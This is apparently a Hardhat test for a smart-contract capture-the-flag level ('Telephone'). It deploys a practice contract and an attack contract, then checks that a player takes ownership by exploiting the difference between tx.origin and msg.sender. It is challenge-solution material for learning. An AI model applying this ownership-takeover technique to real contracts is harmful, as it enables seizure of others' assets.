const { expect } = require("chai");
const { ethers } = require("hardhat");

describe("Level 4 - Telephone", function () {
  it("should change owner via the attack contract", async function () {
    const [deployer, player] = await ethers.getSigners();

    const Telephone = await ethers.getContractFactory("Telephone");
    const telephone = await Telephone.deploy();
    await telephone.deployed();

    expect(await telephone.owner()).to.equal(deployer.address);

    const Attack = await ethers.getContractFactory("TelephoneAttack");
    const attack = await Attack.deploy(telephone.address);
    await attack.deployed();

    // player calls attack contract, which calls telephone
    // tx.origin = player, msg.sender = attack contract
    // so the check passes ez
    await attack.connect(player).attack(player.address);

    expect(await telephone.owner()).to.equal(player.address);
  });
});
